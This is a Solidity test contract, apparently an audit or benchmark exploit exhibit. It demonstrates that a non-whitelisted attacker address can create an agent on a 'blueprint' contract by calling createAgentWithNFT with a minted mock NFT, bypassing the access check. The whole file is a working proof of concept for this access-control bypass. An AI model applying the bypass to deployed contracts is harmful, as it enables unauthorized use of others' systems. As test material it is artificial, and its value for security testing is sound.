// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L10_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal attacker;
    uint256 internal constant TOKEN_ID = 424242;
    bytes32 internal constant ATTACKER_PROJECT_ID = keccak256("attacker-project");

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        attacker = address(0xB0B);
        nft.mint(attacker, TOKEN_ID);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setup();

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker is whitelisted");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            ATTACKER_PROJECT_ID,
            "eyJ0eXBlIjoiREEifQ==",
            address(0),
            "https://app.crestal.network",
            TOKEN_ID
        );

        vm.startPrank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgentViaNFT", address(blueprint), data);
        vm.stopPrank();

        assertTrue(ok, "bypass failed");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "agent not created");
        assertEq(uint256(uint8(blueprint.nftTokenIdMap(TOKEN_ID))), 2, "NFT token not marked used");
    }
}
